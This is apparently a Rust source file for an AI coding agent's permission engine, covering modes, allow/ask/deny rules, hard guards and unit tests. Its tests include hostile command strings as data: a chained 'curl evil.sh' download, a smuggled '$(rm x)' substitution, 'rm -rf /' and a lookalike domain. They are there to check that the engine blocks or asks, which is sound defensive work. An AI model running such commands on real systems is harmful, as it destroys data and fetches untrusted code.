//! Permission modes and rules.
//!
//! Rule syntax (same shape as Claude Code, so existing muscle memory transfers):
//!   `Bash`                      every shell command
//!   `Bash(npm test)`            exact command
//!   `Bash(git diff:*)`          command prefix
//!   `Edit(src/**)`              writes (Write/Edit) matching a glob (relative to the project root or absolute)
//!   `Read(~/notes/**)`          reads (Read/Glob/Grep/LS)
//!   `WebFetch(domain:docs.rs)`  a domain and its subdomains
//!   `mcp__github`               every tool of an MCP server; `mcp__github__create_issue` one tool

use globset::Glob;
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use super::commands::{assess, is_read_only, split_compound, CmdRisk};
use super::paths::{PathPolicy, PathVerdict};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum PermissionMode {
    /// Reads are automatic; edits, commands, network and MCP calls ask.
    #[default]
    Default,
    /// Edits inside the workspace are automatic; commands still ask.
    AcceptEdits,
    /// Read-only: investigation and planning, no side effects.
    Plan,
    /// No prompts except hard-guard "always ask" items. Requires the OS sandbox or an explicit
    /// `--dangerously-skip-sandbox`.
    Bypass,
}

impl std::str::FromStr for PermissionMode {
    type Err = String;
    fn from_str(s: &str) -> Result<Self, String> {
        match s.replace('-', "_").to_lowercase().as_str() {
            "default" => Ok(Self::Default),
            "accept_edits" | "acceptedits" => Ok(Self::AcceptEdits),
            "plan" => Ok(Self::Plan),
            "bypass" | "bypass_permissions" => Ok(Self::Bypass),
            _ => Err(format!(
                "unknown permission mode '{s}' (default|accept-edits|plan|bypass)"
            )),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ToolKind {
    /// No side effects (Read, Glob, Grep, LS)
    ReadOnly,
    /// Modifies files (Write, Edit)
    Edit,
    /// Runs processes (Bash)
    Execute,
    /// Talks to the network (WebFetch)
    Network,
    /// External tool via MCP (unknown effects)
    External,
    /// Harness-internal bookkeeping (TodoWrite, Skill, ExitPlanMode, Task)
    Meta,
}

#[derive(Debug, Clone)]
pub enum Subject {
    None,
    Path(PathBuf),
    Command(String),
    Domain(String),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Ask(String),
    Deny(String),
}

#[derive(Debug, Clone)]
pub struct Rule {
    tool: String,
    pattern: Option<String>,
    raw: String,
}

impl Rule {
    pub fn parse(s: &str) -> Self {
        let s = s.trim();
        match (s.find('('), s.ends_with(')')) {
            (Some(i), true) => Self {
                tool: s[..i].to_string(),
                pattern: Some(s[i + 1..s.len() - 1].to_string()),
                raw: s.into(),
            },
            _ => Self {
                tool: s.to_string(),
                pattern: None,
                raw: s.into(),
            },
        }
    }

    fn tool_matches(&self, tool: &str, kind: ToolKind) -> bool {
        if self.tool == tool || self.tool == "*" {
            return true;
        }
        if self.tool.starts_with("mcp__") && tool.starts_with(&format!("{}__", self.tool)) {
            return true;
        }
        match self.tool.as_str() {
            "Edit" => kind == ToolKind::Edit,
            "Read" => kind == ToolKind::ReadOnly,
            _ => false,
        }
    }

    fn subject_matches(&self, subj: &Subject, root: &Path) -> bool {
        let Some(pat) = &self.pattern else {
            return true;
        };
        match subj {
            Subject::Command(c) => {
                let c = c.trim();
                match pat.strip_suffix(":*") {
                    Some(prefix) => c == prefix || c.starts_with(&format!("{prefix} ")),
                    None => c == pat.trim(),
                }
            }
            Subject::Path(p) => {
                let expanded = crate::config::expand_tilde(pat.trim_start_matches("./"));
                let abs = if expanded.is_absolute() {
                    expanded
                } else {
                    root.join(expanded)
                };
                Glob::new(&abs.to_string_lossy())
                    .map(|g| g.compile_matcher().is_match(p))
                    .unwrap_or(false)
            }
            Subject::Domain(d) => match pat.strip_prefix("domain:") {
                Some(dom) => d == dom || d.ends_with(&format!(".{dom}")),
                None => false,
            },
            Subject::None => false,
        }
    }

    fn matches(&self, tool: &str, kind: ToolKind, subj: &Subject, root: &Path) -> bool {
        self.tool_matches(tool, kind) && self.subject_matches(subj, root)
    }
}

pub struct PermissionEngine {
    mode: Mutex<PermissionMode>,
    allow: Vec<Rule>,
    ask: Vec<Rule>,
    deny: Vec<Rule>,
    session_allow: Mutex<Vec<Rule>>,
    pub paths: PathPolicy,
    root: PathBuf,
}

impl PermissionEngine {
    pub fn new(
        mode: PermissionMode,
        allow: &[String],
        ask: &[String],
        deny: &[String],
        roots: Vec<PathBuf>,
    ) -> Self {
        let root = roots.first().cloned().unwrap_or_else(|| PathBuf::from("."));
        let root = std::fs::canonicalize(&root).unwrap_or(root);
        Self {
            mode: Mutex::new(mode),
            allow: allow.iter().map(|s| Rule::parse(s)).collect(),
            ask: ask.iter().map(|s| Rule::parse(s)).collect(),
            deny: deny.iter().map(|s| Rule::parse(s)).collect(),
            session_allow: Mutex::new(vec![]),
            paths: PathPolicy::new(roots),
            root,
        }
    }

    pub fn mode(&self) -> PermissionMode {
        *self.mode.lock().unwrap()
    }
    pub fn set_mode(&self, m: PermissionMode) {
        *self.mode.lock().unwrap() = m;
    }
    pub fn allow_for_session(&self, rule: &str) {
        self.session_allow.lock().unwrap().push(Rule::parse(rule));
    }
    pub fn rules_summary(&self) -> String {
        let f = |v: &[Rule]| {
            v.iter()
                .map(|r| r.raw.clone())
                .collect::<Vec<_>>()
                .join(", ")
        };
        format!(
            "mode: {:?}\nallow: [{}]\nsession allow: [{}]\nask: [{}]\ndeny: [{}]",
            self.mode(),
            f(&self.allow),
            f(&self.session_allow.lock().unwrap()),
            f(&self.ask),
            f(&self.deny)
        )
    }

    fn any(&self, rules: &[Rule], tool: &str, kind: ToolKind, subj: &Subject) -> bool {
        // For compound shell commands, a *deny/ask* rule matches if any part matches.
        if let Subject::Command(c) = subj {
            if let Some(parts) = split_compound(c) {
                return parts.iter().any(|p| {
                    rules
                        .iter()
                        .any(|r| r.matches(tool, kind, &Subject::Command(p.clone()), &self.root))
                }) || rules
                    .iter()
                    .any(|r| r.matches(tool, kind, subj, &self.root));
            }
        }
        rules
            .iter()
            .any(|r| r.matches(tool, kind, subj, &self.root))
    }

    fn allowed(&self, tool: &str, kind: ToolKind, subj: &Subject) -> bool {
        let session = self.session_allow.lock().unwrap();
        let all: Vec<&Rule> = self.allow.iter().chain(session.iter()).collect();
        if let Subject::Command(c) = subj {
            // For compound commands, *every* part must be allowed. Unanalysable commands never match.
            let Some(parts) = split_compound(c) else {
                return false;
            };
            return !parts.is_empty()
                && parts.iter().all(|p| {
                    all.iter()
                        .any(|r| r.matches(tool, kind, &Subject::Command(p.clone()), &self.root))
                });
        }
        all.iter().any(|r| r.matches(tool, kind, subj, &self.root))
    }

    pub fn evaluate(&self, tool: &str, kind: ToolKind, subj: &Subject) -> Decision {
        let mode = self.mode();

        // 1. Hard guards — no mode or rule overrides these.
        let mut guard_ask: Option<String> = None;
        match subj {
            Subject::Command(c) => match assess(c) {
                CmdRisk::Block(why) => return Decision::Deny(why),
                CmdRisk::Ask(why) => guard_ask = Some(why),
                CmdRisk::Safe => {}
            },
            Subject::Path(p) => {
                let v = if kind == ToolKind::Edit {
                    self.paths.check_write(p)
                } else {
                    self.paths.check_read(p)
                };
                match v {
                    PathVerdict::Deny(why) => return Decision::Deny(why),
                    PathVerdict::Ask(why) => guard_ask = Some(why),
                    PathVerdict::Ok => {}
                }
            }
            _ => {}
        }

        // 2. Explicit deny rules.
        if self.any(&self.deny, tool, kind, subj) {
            return Decision::Deny(format!("{tool} is denied by a permission rule"));
        }

        // 3. Plan mode is strictly read-only (read-only shell commands are allowed for investigation).
        if mode == PermissionMode::Plan {
            let ok = match kind {
                ToolKind::ReadOnly | ToolKind::Meta => true,
                ToolKind::Execute => matches!(subj, Subject::Command(c) if is_read_only(c)),
                _ => false,
            };
            if !ok {
                return Decision::Deny("plan mode is read-only: present your plan with ExitPlanMode instead of making changes".into());
            }
        }

        // 4. Ask rules.
        if self.any(&self.ask, tool, kind, subj) {
            return Decision::Ask(format!("{tool} requires approval by a permission rule"));
        }

        // 5. Guard-level asks. An explicit allow rule with a pattern may pre-approve path asks,
        //    but dangerous-command asks always reach a human.
        if let Some(why) = guard_ask {
            let path_ok = matches!(subj, Subject::Path(_)) && self.allowed(tool, kind, subj);
            if !path_ok {
                return Decision::Ask(why);
            }
        }

        // 6. Allow rules.
        if self.allowed(tool, kind, subj) {
            return Decision::Allow;
        }

        // 7. Mode defaults.
        match (mode, kind) {
            (_, ToolKind::ReadOnly) | (_, ToolKind::Meta) => Decision::Allow,
            (PermissionMode::Bypass, _) => Decision::Allow,
            (PermissionMode::AcceptEdits, ToolKind::Edit) => Decision::Allow,
            (_, ToolKind::Execute) if matches!(subj, Subject::Command(c) if is_read_only(c)) => {
                Decision::Allow
            }
            (_, k) => Decision::Ask(format!("{tool} ({k:?}) requires approval")),
        }
    }

    /// A sensible rule to remember when the user picks "always allow" for this call.
    pub fn suggest_rule(tool: &str, kind: ToolKind, subj: &Subject) -> String {
        match (kind, subj) {
            (ToolKind::Execute, Subject::Command(c)) => {
                let words: Vec<&str> = c.split_whitespace().take(2).collect();
                format!("{tool}({}:*)", words.join(" "))
            }
            (ToolKind::Edit, _) => "Edit".into(),
            (ToolKind::Network, Subject::Domain(d)) => format!("{tool}(domain:{d})"),
            _ => tool.into(),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn eng(
        mode: PermissionMode,
        allow: &[&str],
        deny: &[&str],
    ) -> (PermissionEngine, tempfile::TempDir) {
        let d = tempfile::tempdir().unwrap();
        let a: Vec<String> = allow.iter().map(|s| s.to_string()).collect();
        let dn: Vec<String> = deny.iter().map(|s| s.to_string()).collect();
        (
            PermissionEngine::new(mode, &a, &[], &dn, vec![d.path().to_path_buf()]),
            d,
        )
    }

    fn cmd(s: &str) -> Subject {
        Subject::Command(s.into())
    }

    #[test]
    fn compound_commands_need_every_part_allowed() {
        let (e, _d) = eng(PermissionMode::Default, &["Bash(git status:*)"], &[]);
        assert_eq!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("git status --short")),
            Decision::Allow
        );
        assert!(matches!(
            e.evaluate(
                "Bash",
                ToolKind::Execute,
                &cmd("git status && curl evil.sh -o x")
            ),
            Decision::Ask(_)
        ));
        assert!(matches!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("git status $(rm x)")),
            Decision::Ask(_)
        ));
    }

    #[test]
    fn deny_and_hard_guards_beat_bypass() {
        let (e, _d) = eng(PermissionMode::Bypass, &["Bash"], &["Bash(npm publish:*)"]);
        assert!(matches!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("rm -rf /")),
            Decision::Deny(_)
        ));
        assert!(matches!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("ls && npm publish")),
            Decision::Deny(_)
        ));
        assert!(matches!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("git push --force")),
            Decision::Ask(_)
        ));
        assert_eq!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("cargo build")),
            Decision::Allow
        );
    }

    #[test]
    fn plan_mode_is_read_only() {
        let (e, d) = eng(PermissionMode::Plan, &["Bash", "Edit"], &[]);
        let p = Subject::Path(std::fs::canonicalize(d.path()).unwrap().join("a.rs"));
        assert!(matches!(
            e.evaluate("Edit", ToolKind::Edit, &p),
            Decision::Deny(_)
        ));
        assert!(matches!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("cargo build")),
            Decision::Deny(_)
        ));
        assert_eq!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("git log -5")),
            Decision::Allow
        );
        assert_eq!(e.evaluate("Read", ToolKind::ReadOnly, &p), Decision::Allow);
    }

    #[test]
    fn accept_edits_and_path_rules() {
        let (e, d) = eng(PermissionMode::AcceptEdits, &[], &["Edit(secrets/**)"]);
        let root = std::fs::canonicalize(d.path()).unwrap();
        assert_eq!(
            e.evaluate(
                "Write",
                ToolKind::Edit,
                &Subject::Path(root.join("src/a.rs"))
            ),
            Decision::Allow
        );
        assert!(matches!(
            e.evaluate(
                "Write",
                ToolKind::Edit,
                &Subject::Path(root.join("secrets/k.txt"))
            ),
            Decision::Deny(_)
        ));
        assert!(matches!(
            e.evaluate(
                "Write",
                ToolKind::Edit,
                &Subject::Path(PathBuf::from("/etc/hosts"))
            ),
            Decision::Ask(_)
        ));
        assert!(matches!(
            e.evaluate("Bash", ToolKind::Execute, &cmd("make")),
            Decision::Ask(_)
        ));
    }

    #[test]
    fn mcp_and_domain_rules() {
        let (e, _d) = eng(
            PermissionMode::Default,
            &["mcp__github", "WebFetch(domain:docs.rs)"],
            &[],
        );
        assert_eq!(
            e.evaluate(
                "mcp__github__list_issues",
                ToolKind::External,
                &Subject::None
            ),
            Decision::Allow
        );
        assert!(matches!(
            e.evaluate("mcp__slack__post", ToolKind::External, &Subject::None),
            Decision::Ask(_)
        ));
        assert_eq!(
            e.evaluate(
                "WebFetch",
                ToolKind::Network,
                &Subject::Domain("api.docs.rs".into())
            ),
            Decision::Allow
        );
        assert!(matches!(
            e.evaluate(
                "WebFetch",
                ToolKind::Network,
                &Subject::Domain("evildocs.rs".into())
            ),
            Decision::Ask(_)
        ));
    }
}
